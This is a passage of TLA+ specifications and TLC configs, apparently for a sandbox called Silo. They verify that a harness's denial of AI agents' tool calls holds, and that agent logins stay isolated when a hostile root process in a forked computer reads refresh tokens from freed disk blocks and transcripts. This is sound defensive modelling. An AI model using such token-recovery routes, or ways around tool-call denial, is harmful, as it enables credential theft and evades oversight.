W_HookReason == ~(saw["a2"] = "reason" /\ turn["A"] = "done")
W_ProbeFallback == ~(saw["a2"] = "error" /\ ~hookOK /\ turn["A"] = "done")
W_StatefulOK == ~(saw["b1"] = "error" /\ turn["B"] = "done")
W_AllowedRan == ~(ex["e1"] = "ran" /\ turn["E"] = "done")
W_Collateral == ~(ex["a1"] = "failed")
W_CrashRecovered == ~(<< "boundary_restart", "x" >> \in rec /\ armed = {} /\
                      \A k \in CleanConvs : turn[k] = "done")
W_DropRecovered == ~(\E k \in CleanConvs : << "abandoned", k >> \in rec /\ turn[k] = "done"
                      /\ retries[k] = 1)
W_RefusedRetry == ~(<< "refused_retry", "U" >> \in rec)
W_Mismatch == ~(<< "mismatch", "e1" >> \in rec)
W_ServerRecorded == ~(<< "ran_at_provider", "s1" >> \in rec /\ turn["S"] = "done")
W_SideIgnored == ~(<< "side_request", "x" >> \in rec /\ ex["a2"] = "failed")
=============================================================================
```

### Traffic configs: the hardened protocol

`HL_AEU.cfg`

```
\* SiloTrafficDenial: hardened protocol, safety and liveness, conversations A E U
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "E", "U"}
  Eager = TRUE
  Hook = TRUE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "DisarmAck", "ArmSet", "WholeReply", "Anchored", "EndOnRetry", "DurableWin", "Withhold", "RefuseRetry", "ServerTruth", "Unchanged", "CompareFacts", "OwnProcessOnly"}
INVARIANTS
  TypeOK
  DeniedNeverRuns
  NoTorn
  NoFalseDenial
  NoUnjustFailure
  SeenAsOwnCallWithError
  NextTurnAccepted
  NoRegenAfterWithhold
  LieFlagged
  NoPartialWithhold
  NoSilentChange
PROPERTIES
  TurnsEnd
  CleanTurnsDone
  ProbeEndsDisarmed
```

`P_AEU.cfg`

```
\* SiloTrafficDenial: probe
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "E", "U"}
  Eager = TRUE
  Hook = TRUE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "DisarmAck", "ArmSet", "WholeReply", "Anchored", "EndOnRetry", "DurableWin", "Withhold", "RefuseRetry", "ServerTruth", "Unchanged", "CompareFacts", "OwnProcessOnly"}
INVARIANTS
  TypeOK
  DeniedNeverRuns
  NoTorn
  NoFalseDenial
  NoUnjustFailure
  SeenAsOwnCallWithError
  NextTurnAccepted
  NoRegenAfterWithhold
  LieFlagged
  NoPartialWithhold
  NoSilentChange
```

`P_AEUS.cfg`

```
\* SiloTrafficDenial: probe
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "E", "U", "S"}
  Eager = TRUE
  Hook = TRUE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "DisarmAck", "ArmSet", "WholeReply", "Anchored", "EndOnRetry", "DurableWin", "Withhold", "RefuseRetry", "ServerTruth", "Unchanged", "CompareFacts", "OwnProcessOnly"}
INVARIANTS
  TypeOK
  DeniedNeverRuns
  NoTorn
  NoFalseDenial
  NoUnjustFailure
  SeenAsOwnCallWithError
  NextTurnAccepted
  NoRegenAfterWithhold
  LieFlagged
  NoPartialWithhold
  NoSilentChange
```

`H_ABEU.cfg`

```
\* SiloTrafficDenial: hardened protocol, safety, conversations A B E U
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "B", "E", "U"}
  Eager = TRUE
  Hook = TRUE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "DisarmAck", "ArmSet", "WholeReply", "Anchored", "EndOnRetry", "DurableWin", "Withhold", "RefuseRetry", "ServerTruth", "Unchanged", "CompareFacts", "OwnProcessOnly"}
INVARIANTS
  TypeOK
  DeniedNeverRuns
  NoTorn
  NoFalseDenial
  NoUnjustFailure
  SeenAsOwnCallWithError
  NextTurnAccepted
  NoRegenAfterWithhold
  LieFlagged
  NoPartialWithhold
  NoSilentChange
```

`HL_BUS.cfg`

```
\* SiloTrafficDenial: hardened protocol, safety and liveness, conversations B U S
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"B", "U", "S"}
  Eager = TRUE
  Hook = TRUE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "DisarmAck", "ArmSet", "WholeReply", "Anchored", "EndOnRetry", "DurableWin", "Withhold", "RefuseRetry", "ServerTruth", "Unchanged", "CompareFacts", "OwnProcessOnly"}
INVARIANTS
  TypeOK
  DeniedNeverRuns
  NoTorn
  NoFalseDenial
  NoUnjustFailure
  SeenAsOwnCallWithError
  NextTurnAccepted
  NoRegenAfterWithhold
  LieFlagged
  NoPartialWithhold
  NoSilentChange
PROPERTIES
  TurnsEnd
  CleanTurnsDone
  ProbeEndsDisarmed
```

`HL_BES.cfg`

```
\* SiloTrafficDenial: hardened protocol, safety and liveness, conversations B E S
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"B", "E", "S"}
  Eager = TRUE
  Hook = TRUE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "DisarmAck", "ArmSet", "WholeReply", "Anchored", "EndOnRetry", "DurableWin", "Withhold", "RefuseRetry", "ServerTruth", "Unchanged", "CompareFacts", "OwnProcessOnly"}
INVARIANTS
  TypeOK
  DeniedNeverRuns
  NoTorn
  NoFalseDenial
  NoUnjustFailure
  SeenAsOwnCallWithError
  NextTurnAccepted
  NoRegenAfterWithhold
  LieFlagged
  NoPartialWithhold
  NoSilentChange
PROPERTIES
  TurnsEnd
  CleanTurnsDone
  ProbeEndsDisarmed
```

### Traffic configs: the plan as written

`TN-DeniedNeverRuns.cfg`

```
\* SiloTrafficDenial: plan as written: DeniedNeverRuns
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "B", "E", "U", "S"}
  Eager = TRUE
  Hook = FALSE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "Withhold", "Unchanged"}
INVARIANTS
  TypeOK
  DeniedNeverRuns
```

`TN-NoTorn.cfg`

```
\* SiloTrafficDenial: plan as written: NoTorn
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "B", "E", "U", "S"}
  Eager = TRUE
  Hook = FALSE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "Withhold", "Unchanged"}
INVARIANTS
  TypeOK
  NoTorn
```

`TN-NoFalseDenial.cfg`

```
\* SiloTrafficDenial: plan as written: NoFalseDenial
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "B", "E", "U", "S"}
  Eager = TRUE
  Hook = FALSE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "Withhold", "Unchanged"}
INVARIANTS
  TypeOK
  NoFalseDenial
```

`TN-NoUnjustFailure.cfg`

```
\* SiloTrafficDenial: plan as written: NoUnjustFailure
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "B", "E", "U", "S"}
  Eager = TRUE
  Hook = FALSE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "Withhold", "Unchanged"}
INVARIANTS
  TypeOK
  NoUnjustFailure
```

`TN-NoRegenAfterWithhold.cfg`

```
\* SiloTrafficDenial: plan as written: NoRegenAfterWithhold
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "B", "E", "U", "S"}
  Eager = TRUE
  Hook = FALSE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "Withhold", "Unchanged"}
INVARIANTS
  TypeOK
  NoRegenAfterWithhold
```

`TN-LieFlagged.cfg`

```
\* SiloTrafficDenial: plan as written: LieFlagged
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "B", "E", "U", "S"}
  Eager = TRUE
  Hook = FALSE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "Withhold", "Unchanged"}
INVARIANTS
  TypeOK
  LieFlagged
```

`TN-NoPartialWithhold.cfg`

```
\* SiloTrafficDenial: plan as written: NoPartialWithhold
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "B", "E", "U", "S"}
  Eager = TRUE
  Hook = FALSE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "Withhold", "Unchanged"}
INVARIANTS
  TypeOK
  NoPartialWithhold
```

`TN-live.cfg`

```
\* SiloTrafficDenial: plan as written, liveness
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"B", "E"}
  Eager = TRUE
  Hook = FALSE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "Withhold", "Unchanged"}
INVARIANTS
  TypeOK
PROPERTIES
  ProbeEndsDisarmed
```

`TN-reply.cfg`

```
\* SiloTrafficDenial: the replaced decision (denied-call-in-the-reply): the call replaced in the reply
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"B"}
  Eager = TRUE
  Hook = FALSE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "Withhold"}
INVARIANTS
  TypeOK
  NoSilentChange
  NextTurnAccepted
```

### Traffic configs: requirements off, planted faults and witnesses

Each is `HL_AEU.cfg` changed as the table says, without its temporal properties unless one is
named. One of each kind is printed in full.

| Config | Conversations | Rules | Other constants | Checks |
|---|---|---|---|---|
| `TA-Anchored` | A E U | without `Anchored` | as hardened | every invariant |
| `TA-ArmAck` | A E U | without `ArmAck` | as hardened | every invariant |
| `TA-ArmSet` | A B E U | without `ArmSet` | as hardened | every invariant |
| `TA-CompareFacts` | A E U | without `CompareFacts` | as hardened | every invariant |
| `TA-DisarmAck` | A E U | without `DisarmAck` | as hardened | every invariant |
| `TA-DurableWin-reset` | A E U | without `DurableWin` | `RestartReset = TRUE` | every invariant |
| `TA-DurableWin` | A E U | without `DurableWin` | as hardened | every invariant |
| `TA-EndOnRetry` | A E U | without `EndOnRetry` | as hardened | every invariant |
| `TA-OwnProcessOnly` | A E U | without `OwnProcessOnly` | as hardened | every invariant |
| `TA-RefuseRetry` | A E U | without `RefuseRetry` | as hardened | every invariant |
| `TA-ServerTruth` | E U S | without `ServerTruth` | as hardened | every invariant |
| `TA-Unchanged` | B E U | without `Unchanged` | as hardened | every invariant |
| `TA-WholeReply` | A E U | without `WholeReply` | as hardened | every invariant |
| `TA-Withhold` | A E U | without `Withhold` | as hardened | every invariant |
| `TM-never_disarm` | A E | all | `Mutant = "never_disarm"` | `ProbeEndsDisarmed` |
| `TM-never_release` | A E | all | `Mutant = "never_release"` | `TurnsEnd` |
| `TM-refuse_all` | A E | all | `Mutant = "refuse_all"` | `CleanTurnsDone` |
| `TW-W_AllowedRan` | E | all | as hardened | `W_AllowedRan` |
| `TW-W_Collateral` | A | all | as hardened | `W_Collateral` |
| `TW-W_CrashRecovered` | A E | all | as hardened | `W_CrashRecovered` |
| `TW-W_DropRecovered` | A E | all | as hardened | `W_DropRecovered` |
| `TW-W_HookReason` | A | all | as hardened | `W_HookReason` |
| `TW-W_Mismatch` | E | all | as hardened | `W_Mismatch` |
| `TW-W_ProbeFallback` | A | all | as hardened | `W_ProbeFallback` |
| `TW-W_RefusedRetry` | U | all | as hardened | `W_RefusedRetry` |
| `TW-W_ServerRecorded` | S | all | as hardened | `W_ServerRecorded` |
| `TW-W_SideIgnored` | A | all | as hardened | `W_SideIgnored` |
| `TW-W_StatefulOK` | B | all | as hardened | `W_StatefulOK` |

`TA-ArmAck.cfg`

```
\* SiloTrafficDenial: hardened without ArmAck
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "E", "U"}
  Eager = TRUE
  Hook = TRUE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"DisarmAck", "ArmSet", "WholeReply", "Anchored", "EndOnRetry", "DurableWin", "Withhold", "RefuseRetry", "ServerTruth", "Unchanged", "CompareFacts", "OwnProcessOnly"}
INVARIANTS
  TypeOK
  DeniedNeverRuns
  NoTorn
  NoFalseDenial
  NoUnjustFailure
  SeenAsOwnCallWithError
  NextTurnAccepted
  NoRegenAfterWithhold
  LieFlagged
  NoPartialWithhold
  NoSilentChange
```

`TM-never_release.cfg`

```
\* SiloTrafficDenial: hardened, mutant never_release
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A", "E"}
  Eager = TRUE
  Hook = TRUE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "never_release"
  Rules = {"ArmAck", "DisarmAck", "ArmSet", "WholeReply", "Anchored", "EndOnRetry", "DurableWin", "Withhold", "RefuseRetry", "ServerTruth", "Unchanged", "CompareFacts", "OwnProcessOnly"}
INVARIANTS
  TypeOK
PROPERTIES
  TurnsEnd
```

`TW-W_HookReason.cfg`

```
\* SiloTrafficDenial: witness W_HookReason
\* ACTIONS: StartReply ArriveCall Decide ReleaseCall CutReply Exec Finish SendResults BGetResults BForward Retry ProbeRecv BRecvAck Crash Abandon SideRequest HookRemoved Terminating
SPECIFICATION Spec
CONSTANTS
  Convs = {"A"}
  Eager = TRUE
  Hook = TRUE
  Hostile = TRUE
  RestartReset = FALSE
  MaxFaults = 1
  RetryCap = 1
  Mutant = "none"
  Rules = {"ArmAck", "DisarmAck", "ArmSet", "WholeReply", "Anchored", "EndOnRetry", "DurableWin", "Withhold", "RefuseRetry", "ServerTruth", "Unchanged", "CompareFacts", "OwnProcessOnly"}
INVARIANTS
  W_HookReason
```

### `SiloLoginIsolation.tla`

```tla
-------------------------- MODULE SiloLoginIsolation --------------------------
(***************************************************************************)
(* An agent program's login across checkpoints, restores and forks, as     *)
(* `login-handling`, `fork-and-sign-in` and `logins` describe it.          *)
(*                                                                         *)
(* The provider issues a login as a family of refresh tokens. Each refresh *)
(* replaces the token (rotation), and a token used again after it was      *)
(* replaced revokes the whole family (reuse detection, OAuth 2.1). A token *)
(* is written here as its generation g; the family started at `fam` and    *)
(* the token the provider accepts now is `cur`.                            *)
(*                                                                         *)
(* A Linux computer's disk holds a token in three places: the program's    *)
(* login file; blocks ext4 freed and did not zero, where each earlier      *)
(* version of the file stays after a refresh writes a new one; and copies  *)
(* in allocated files, such as a transcript that a conversation carries    *)
(* into a fork (`conversation-resumes-in-a-copy`) after a tool call printed *)
(* the login. A fork boots from a copy of the disk; memory is not copied.  *)
(* A hostile process with root in the fork reads the raw disk.             *)
(*                                                                         *)
(* Silo's choices are requirements in `Rules`. `Vault` is the other design *)
(* of `logins`: the computer holds a placeholder and the boundary holds    *)
(* the token and renews it once for every computer that uses it.           *)
(***************************************************************************)
EXTENDS Naturals, FiniteSets

CONSTANTS
  Rules,       \* the requirements in force
  Hostile,     \* a hostile process in the fork reads its disk and uses what it finds
  MaxExpire,   \* times a token expires and a program must renew it
  MaxSignIns,  \* times you sign in to main
  Mutant       \* "none", or "provider_down" for the liveness check

Comp == {"M", "F"}
Gens == 1..(MaxSignIns + MaxExpire + 1)
P == 100              \* a placeholder: no token, outside every generation
Own == 101            \* the fork's own sign-in, a family of its own
R(x) == x \in Rules

VARIABLES
  cur, fam, revoked,  \* the provider's view of main's login family
  file,               \* [Comp -> Gens \cup {0, P, Own}] the program's login file
  free,               \* [Comp -> SUBSET Gens] earlier versions in freed blocks
  trans,              \* [Comp -> SUBSET (Gens \cup {P})] copies in allocated files
  need,               \* [Comp -> BOOLEAN] the program's access token expired
  vault,              \* the generation the boundary holds, under Vault
  cp,                 \* the checkpoint of main: [taken, file, free, trans]
  forked, restored, carried,
  stolen, used,       \* what the hostile process found, and what it already used
  expires, signins,
  mainLost,           \* main's program was signed out without you signing out
  leaked,             \* a token from a fork's disk worked for someone outside
  forkRevoked,        \* a token from a fork's disk revoked main's login
  rec

vars == << cur, fam, revoked, file, free, trans, need, vault, cp, forked, restored,
           carried, stolen, used, expires, signins, mainLost, leaked, forkRevoked, rec >>

Alive(c) == c = "M" \/ forked
HasLogin(c) == file[c] # 0
MainValid ==
  /\ cur > 0 /\ ~revoked /\ ~need["M"]
  /\ \/ file["M"] = cur
     \/ file["M"] = P /\ vault = cur
Disk(c) == [file |-> file[c], free |-> free[c], trans |-> trans[c]]

Init ==
  /\ cur = 0 /\ fam = 0 /\ revoked = FALSE
  /\ file = [c \in Comp |-> 0]
  /\ free = [c \in Comp |-> {}]
  /\ trans = [c \in Comp |-> {}]
  /\ need = [c \in Comp |-> FALSE]
  /\ vault = 0
  /\ cp = [taken |-> FALSE, file |-> 0, free |-> {}, trans |-> {}]
  /\ forked = FALSE /\ restored = FALSE /\ carried = FALSE
  /\ stolen = {} /\ used = {}
  /\ expires = 0 /\ signins = 0
  /\ mainLost = FALSE /\ leaked = FALSE /\ forkRevoked = FALSE
  /\ rec = {}

(* You sign in to main the vendor's way, at first or once its program has *)
(* cleared a refused login: a new family.                                  *)
SignIn ==
  /\ signins < MaxSignIns /\ file["M"] = 0
  /\ LET g == cur + 1 IN
       /\ cur' = g /\ fam' = g /\ revoked' = FALSE
       /\ IF R("Vault")
            THEN /\ file' = [file EXCEPT !["M"] = P]
                 /\ vault' = g
            ELSE /\ file' = [file EXCEPT !["M"] = g]
                 /\ UNCHANGED vault
  /\ need' = [need EXCEPT !["M"] = FALSE]
  /\ signins' = signins + 1
  /\ UNCHANGED << free, trans, cp, forked, restored, carried, stolen, used, expires, mainLost,
                  leaked, forkRevoked, rec >>

(* A program's access token expires; it must renew before its next use.    *)
Expire(c) ==
  /\ Alive(c) /\ HasLogin(c) /\ ~need[c] /\ expires < MaxExpire
  /\ need' = [need EXCEPT ![c] = TRUE]
  /\ expires' = expires + 1
  /\ UNCHANGED << cur, fam, revoked, file, free, trans, vault, cp, forked, restored,
                  carried, stolen, used, signins, mainLost, leaked, forkRevoked, rec >>

(* The program renews with the token in its file. The new file is written  *)
(* and the old version stays in freed blocks. A token that was replaced    *)
(* revokes the family; a refused program clears its login, as Claude Code  *)
(* does on `invalid_grant`.                                                *)
Refresh(c) ==
  LET t == file[c] IN
  /\ Alive(c) /\ need[c] /\ HasLogin(c)
  /\ CASE t = Own ->
            /\ need' = [need EXCEPT ![c] = FALSE]
            /\ UNCHANGED << cur, fam, revoked, file, free, vault, mainLost, rec >>
       [] t = P ->
            \* The boundary renews once, with the one real token, for every computer.
            /\ Mutant # "provider_down" /\ ~revoked /\ vault = cur
            /\ cur' = cur + 1 /\ vault' = cur + 1
            /\ need' = [need EXCEPT ![c] = FALSE]
            /\ UNCHANGED << fam, revoked, file, free, mainLost, rec >>
       [] t = cur /\ ~revoked ->
            /\ Mutant # "provider_down"
            /\ cur' = cur + 1
            /\ file' = [file EXCEPT ![c] = cur + 1]
            /\ free' = [free EXCEPT ![c] = @ \cup {t}]
            /\ need' = [need EXCEPT ![c] = FALSE]
            /\ UNCHANGED << fam, revoked, vault, mainLost, rec >>
       [] OTHER ->
            /\ revoked' = (revoked \/ (t >= fam /\ t < cur))
            /\ file' = [file EXCEPT ![c] = 0]
            /\ free' = [free EXCEPT ![c] = @ \cup {t}]
            /\ need' = [need EXCEPT ![c] = FALSE]
            /\ mainLost' = (mainLost \/ c = "M")
            /\ rec' = rec \cup {<< "refused", c >>}
            /\ UNCHANGED << cur, fam, vault >>
  /\ UNCHANGED << trans, cp, forked, restored, carried, stolen, used, expires, signins,
                  leaked, forkRevoked >>

(* A tool call in main prints the login, or a debug log keeps it: the      *)
(* transcript that a fork's conversation carries now holds it.             *)
ReadCreds ==
  /\ file["M"] \in Gens \cup {P} /\ file["M"] \notin trans["M"]
  /\ trans' = [trans EXCEPT !["M"] = @ \cup {file["M"]}]
  /\ UNCHANGED << cur, fam, revoked, file, free, need, vault, cp, forked, restored,
                  carried, stolen, used, expires, signins, mainLost, leaked,
                  forkRevoked, rec >>

Checkpoint ==
  /\ ~cp.taken
  /\ cp' = [taken |-> TRUE, file |-> file["M"], free |-> free["M"], trans |-> trans["M"]]
  /\ UNCHANGED << cur, fam, revoked, file, free, trans, need, vault, forked, restored,
                  carried, stolen, used, expires, signins, mainLost, leaked,
                  forkRevoked, rec >>

(* Main's disk goes back to the checkpoint (`what-a-restore-leaves`).      *)
(* KeepLoginOnRestore: the login files of the programs Silo knows keep     *)
(* their current version across the restore.                              *)
Restore ==
  LET f == IF R("KeepLoginOnRestore") THEN file["M"] ELSE cp.file IN
  /\ cp.taken /\ ~restored
  /\ restored' = TRUE
  /\ file' = [file EXCEPT !["M"] = f]
  /\ free' = [free EXCEPT !["M"] = cp.free]
  /\ trans' = [trans EXCEPT !["M"] = cp.trans]
  /\ need' = [need EXCEPT !["M"] = @ \/ (f # file["M"] /\ f \in Gens)]
  /\ UNCHANGED << cur, fam, revoked, vault, cp, forked, carried, stolen, used, expires,
                  signins, mainLost, leaked, forkRevoked, rec >>

(* A fork of main or of its checkpoint. You may say yes to it carrying the *)
(* login (`fork-and-sign-in`). RemoveFile: the login file is left out;     *)
(* its bytes stay in freed blocks unless ZeroFile overwrites them.         *)
(* PunchFree: every block ext4 marks free in the fork's copy is punched.   *)
(* ScrubCopies: every copy of a token of the programs Silo knows, found by *)
(* the token's form, is overwritten in the fork's copy. NoCarryCopy: a     *)
(* login that rotates is never copied; under Vault the fork gets the       *)
(* placeholder.                                                            *)
Fork(src, carry) ==
  LET d == IF src = "M" THEN Disk("M") ELSE [file |-> cp.file, free |-> cp.free, trans |-> cp.trans]
      keep == carry /\ (R("Vault") \/ ~R("NoCarryCopy"))
      left == IF keep \/ ~R("RemoveFile") THEN 0 ELSE d.file
      ffile == IF keep \/ ~R("RemoveFile") THEN d.file ELSE 0
      ffree == IF R("PunchFree") THEN {}
               ELSE d.free \cup (IF left \in Gens /\ ~R("ZeroFile") THEN {left} ELSE {})
  IN
  /\ ~forked /\ (src = "C" => cp.taken)
  /\ forked' = TRUE
  /\ carried' = keep
  /\ file' = [file EXCEPT !["F"] = ffile]
  /\ free' = [free EXCEPT !["F"] = ffree]
  /\ trans' = [trans EXCEPT !["F"] = IF R("ScrubCopies") THEN {} ELSE d.trans]
  /\ need' = [need EXCEPT !["F"] = FALSE]
  /\ rec' = rec \cup (IF carry /\ ~keep THEN {<< "carry_refused", "F" >>} ELSE {})
  /\ UNCHANGED << cur, fam, revoked, vault, cp, restored, stolen, used, expires,
                  signins, mainLost, leaked, forkRevoked >>

(* You sign in again in the fork: a family of its own.                     *)
ForkSignIn ==
  /\ forked /\ file["F"] = 0
  /\ file' = [file EXCEPT !["F"] = Own]
  /\ UNCHANGED << cur, fam, revoked, free, trans, need, vault, cp, forked, restored,
                  carried, stolen, used, expires, signins, mainLost, leaked,
                  forkRevoked, rec >>

(* Hostile: root in the fork reads the raw disk and sends out what it finds. *)
HostileRead ==
  LET found == ({file["F"]} \cup free["F"] \cup trans["F"]) \cap (Gens \cup {Own, P}) IN
  /\ Hostile /\ forked /\ ~(found \subseteq stolen)
  /\ stolen' = stolen \cup found
  /\ UNCHANGED << cur, fam, revoked, file, free, trans, need, vault, cp, forked,
                  restored, carried, used, expires, signins, mainLost, leaked,
                  forkRevoked, rec >>

(* Hostile: the token is used from outside. The current one works and is   *)
(* rotated away from main; a replaced one revokes main's family. A         *)
(* placeholder used from outside is refused: it works only from the        *)
(* computer it was given to.                                               *)
HostileUse(g) ==
  /\ g \in stolen \ used
  /\ used' = used \cup {g}
  /\ IF g \in {Own, P}
       THEN /\ rec' = rec \cup {<< IF g = Own THEN "own_login_used" ELSE "placeholder_refused", "F" >>}
            /\ UNCHANGED << cur, revoked, leaked, forkRevoked >>
       ELSE IF g = cur /\ ~revoked /\ ~R("Vault")
       THEN /\ leaked' = TRUE /\ cur' = cur + 1
            /\ UNCHANGED << revoked, forkRevoked, rec >>
       ELSE IF g >= fam /\ g < cur /\ ~revoked
       THEN /\ revoked' = TRUE /\ forkRevoked' = TRUE
            /\ UNCHANGED << cur, leaked, rec >>
       ELSE /\ rec' = rec \cup {<< "dead_token_used", "F" >>}
            /\ UNCHANGED << cur, revoked, leaked, forkRevoked >>
  /\ UNCHANGED << fam, file, free, trans, need, vault, cp, forked, restored, carried,
                  stolen, expires, signins, mainLost >>

Done ==
  /\ forked /\ restored /\ expires = MaxExpire
  /\ \A c \in Comp : ~need[c] \/ ~HasLogin(c)

Terminating == Done /\ UNCHANGED vars

Next ==
  \/ SignIn \/ ReadCreds \/ Checkpoint \/ Restore \/ ForkSignIn \/ HostileRead
  \/ \E c \in Comp : Expire(c) \/ Refresh(c)
  \/ \E s \in {"M", "C"}, y \in BOOLEAN : Fork(s, y)
  \/ \E g \in Gens \cup {Own, P} : HostileUse(g)
  \/ Terminating

Spec == Init /\ [][Next]_vars /\ WF_vars(SignIn) /\ \A c \in Comp : WF_vars(Refresh(c))

-----------------------------------------------------------------------------
TypeOK ==
  /\ cur \in 0..(MaxSignIns + MaxExpire + 1)
  /\ file \in [Comp -> Gens \cup {0, P, Own}]
  /\ free \in [Comp -> SUBSET Gens]
  /\ trans \in [Comp -> SUBSET (Gens \cup {P})]

(* `login-handling`: no token of main's login is on a fork's disk unless   *)
(* you let the fork carry it.                                              *)
ForkDiskClean ==
  forked => (free["F"] \cup trans["F"] \cup (IF carried THEN {} ELSE {file["F"]})) \cap Gens = {}

(* Nothing from a fork's disk works as main's login for anyone outside.    *)
NoLeak == ~leaked

(* Nothing from a fork's disk signs main out.                              *)
ForkCannotRevokeMain == ~forkRevoked

(* Main's program is never signed out but by you: not by a fork, a restore *)
(* or a copy.                                                              *)
MainNeverSignedOut == ~mainLost

(* Liveness: main ends signed in with a working login.                     *)
MainEndsSignedIn == <>[]MainValid

(* Witnesses, checked as invariants: each must be violated.                *)
W_Rotated == ~(cur >= 3 /\ ~mainLost /\ ~revoked)
W_RestoreKept == ~(restored /\ cp.file \in Gens /\ cp.file < cur /\ MainValid)
W_ForkOwn == ~(file["F"] = Own /\ Own \in used)
W_CarryRefused == ~(<< "carry_refused", "F" >> \in rec)
W_ForkSharesVault == ~(carried /\ file["F"] = P /\ ~need["F"] /\ expires = MaxExpire /\ MainValid)
